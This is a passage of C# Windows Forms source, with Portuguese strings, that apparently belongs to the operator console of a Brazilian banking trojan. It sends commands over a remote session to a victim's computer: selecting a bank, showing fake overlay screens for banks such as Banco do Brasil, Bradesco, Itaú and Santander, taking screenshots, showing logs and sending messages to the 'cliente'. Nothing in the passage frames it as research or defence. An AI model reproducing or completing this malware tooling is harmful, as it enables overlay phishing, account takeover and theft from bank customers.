            _btnSms03Valores.BackColor = Color.FromArgb(200, 200, 200);
            _btnEncerrar.BackColor = Color.FromArgb(200, 50, 50);
        }

        private void CmbBancos_SelectedIndexChanged(object sender, EventArgs e)
        {
            if (_cmbBancos.SelectedIndex < 0) return;

            string bancoSelecionado = _cmbBancos.SelectedItem.ToString();

            if (_bancosPorPais.TryGetValue(_selectedCountry, out var bancos))
            {
                var banco = bancos.FirstOrDefault(b => b.Name == bancoSelecionado);

                if (banco != null && _session?.SendCommandAsync != null)
                {
                    // Enviar SELECT_BANK
                    var cmd = new ScreenCommand
                    {
                        Type = "SELECT_BANK",
                        Payload = banco.Code
                    };

                    try
                    {
                        var task = _session.SendCommandAsync(cmd);
                        task?.Wait(5000);
                        System.Diagnostics.Debug.WriteLine($"[BANK] Banco selecionado: {banco.Code}");
                    }
                    catch (Exception ex)
                    {
                        System.Diagnostics.Debug.WriteLine($"[BANK] Erro ao enviar SELECT_BANK: {ex.Message}");
                    }
                }
            }
        }

        private string GetBankOverlayCommand(string bankCode)
        {
            return bankCode.ToUpper() switch
            {
                "BB" => "SHOW_BB1",
                "BRADESCO" => "SHOW_BRADESCO1",
                "CEF" => "SHOW_CEF1",
                "ITAU" => "SHOW_ITAU1",
                "SANTANDER" => "SHOW_SANTANDER1",
                "SICREDI" => "SHOW_SICREDI1",
                "SICOOB" => "SHOW_SICOOB1",
                "BNB" => "SHOW_BNB1",
                _ => null
            };
        }

        private void ExecuteCommand(string command)
        {
            try
            {
                if (_session == null)
                {
                    System.Diagnostics.Debug.WriteLine($"[CMD] ERRO: _session é nulo. Comando: {command}");
                    MessageBox.Show("Sessão não inicializada. Erro ao enviar comando.", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
                    return;
                }

                var cmd = new ScreenCommand
                {
                    Type = command,
                    Payload = ""
                };

                var task = _session.SendCommandAsync(cmd);
                if (task != null)
                {
                    // Aguarda a tarefa completar
                    task.Wait(5000); // Timeout de 5 segundos
                    System.Diagnostics.Debug.WriteLine($"[CMD] Comando enviado com sucesso: {command}");
                }
                else
                {
                    System.Diagnostics.Debug.WriteLine($"[CMD] ERRO: SendCommandAsync retornou null para {command}");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[CMD] Erro ao executar {command}: {ex.Message}");
                MessageBox.Show($"Erro ao enviar comando: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void SafeExecuteCommand(string command)
        {
            try
            {
                ExecuteCommand(command);
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[SAFE-CMD] Erro em SafeExecuteCommand({command}): {ex.Message}");
            }
        }

        private void ShowMessageDialog()
        {
            using (Form messageForm = new Form())
            {
                messageForm.Text = "Enviar Mensagem para Cliente";
                messageForm.Width = 500;
                messageForm.Height = 250;
                messageForm.StartPosition = FormStartPosition.CenterParent;
                messageForm.FormBorderStyle = FormBorderStyle.FixedDialog;
                messageForm.MaximizeBox = false;
                messageForm.MinimizeBox = false;
                messageForm.BackColor = Color.FromArgb(45, 45, 48);

                Label labelMessage = new Label();
                labelMessage.Text = "Digite a mensagem:";
                labelMessage.Location = new Point(10, 10);
                labelMessage.Width = 470;
                labelMessage.Height = 20;
                labelMessage.ForeColor = Color.White;
                messageForm.Controls.Add(labelMessage);

                TextBox textBoxMessage = new TextBox();
                textBoxMessage.Location = new Point(10, 40);
                textBoxMessage.Width = 460;
                textBoxMessage.Height = 120;
                textBoxMessage.Multiline = true;
                textBoxMessage.WordWrap = true;
                textBoxMessage.ScrollBars = ScrollBars.Vertical;
                textBoxMessage.BackColor = Color.FromArgb(60, 60, 60);
                textBoxMessage.ForeColor = Color.White;
                messageForm.Controls.Add(textBoxMessage);

                Button buttonSend = new Button();
                buttonSend.Text = "Enviar";
                buttonSend.Location = new Point(300, 170);
                buttonSend.Width = 80;
                buttonSend.Height = 30;
                buttonSend.DialogResult = DialogResult.OK;
                buttonSend.BackColor = Color.FromArgb(0, 120, 0);
                buttonSend.ForeColor = Color.White;
                messageForm.Controls.Add(buttonSend);

                Button buttonCancel = new Button();
                buttonCancel.Text = "Cancelar";
                buttonCancel.Location = new Point(390, 170);
                buttonCancel.Width = 80;
                buttonCancel.Height = 30;
                buttonCancel.DialogResult = DialogResult.Cancel;
                buttonCancel.BackColor = Color.FromArgb(120, 0, 0);
                buttonCancel.ForeColor = Color.White;
                messageForm.Controls.Add(buttonCancel);

                if (messageForm.ShowDialog() == DialogResult.OK)
                {
                    string message = textBoxMessage.Text;
                    if (!string.IsNullOrEmpty(message))
                    {
                        SendMessageCommand(message);
                    }
                }
            }
        }

        private void SendMessageCommand(string message)
        {
            try
            {
                var cmd = new ScreenCommand
                {
                    Type = "MESSAGE",
                    Payload = message
                };

                var task = _session?.SendCommandAsync(cmd);
                if (task != null)
                {
                    task.Wait(5000);
                    System.Diagnostics.Debug.WriteLine($"[MESSAGE] Enviado para {_session.PcName}: {message}");
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"[MESSAGE] Erro ao enviar mensagem: {ex.Message}");
                MessageBox.Show($"Erro ao enviar mensagem: {ex.Message}", "Erro", MessageBoxButtons.OK, MessageBoxIcon.Error);
            }
        }

        private void BtnLog_Click(object sender, EventArgs e) => SafeExecuteCommand("SHOW_LOG");
        private void BtnPrint_Click(object sender, EventArgs e) => SafeExecuteCommand("PRINT_SCREEN");
        
        private void BtnTelaFrente_Click(object sender, EventArgs e)
        {
            _telaFrenteAtiva = !_telaFrenteAtiva;
            _btnTelaFrente.BackColor = _telaFrenteAtiva ? Color.FromArgb(50, 200, 50) : Color.FromArgb(200, 200, 200);
            SafeExecuteCommand("SHOW_FRONT");
        }
        
        private void BtnTelaFuncao_Click(object sender, EventArgs e)
        {
            _telaFuncaoAtiva = !_telaFuncaoAtiva;
            _btnTelaFuncao.BackColor = _telaFuncaoAtiva ? Color.FromArgb(50, 200, 50) : Color.FromArgb(200, 200, 200);
            SafeExecuteCommand("SHOW_FUNCTION");
        }
        
        private void BtnExtension_Click(object sender, EventArgs e) => SafeExecuteCommand("SHOW_EXTENSION");

        public void SetAlwaysVisible(bool alwaysVisible)
        {
            this.Visible = alwaysVisible;
        }
    }

    public class BankInfo
    {
        public string Code { get; set; }
        public string Name { get; set; }
        public string FlagCode { get; set; }
        public string OverlayCommand { get; set; }
        public bool IsExtraMenu { get; set; }
    }

    public class DarkMenuRenderer : ToolStripProfessionalRenderer
    {
        public DarkMenuRenderer() : base(new DarkColorTable()) { }
    }

    public class DarkColorTable : ProfessionalColorTable
    {
        public override Color MenuStripGradientBegin => Color.FromArgb(45, 45, 48);
        public override Color MenuStripGradientEnd => Color.FromArgb(45, 45, 48);
        public override Color MenuItemSelectedGradientBegin => Color.FromArgb(62, 62, 66);
        public override Color MenuItemSelectedGradientEnd => Color.FromArgb(62, 62, 66);
        public override Color MenuItemBorder => Color.FromArgb(100, 100, 100);
    }
}
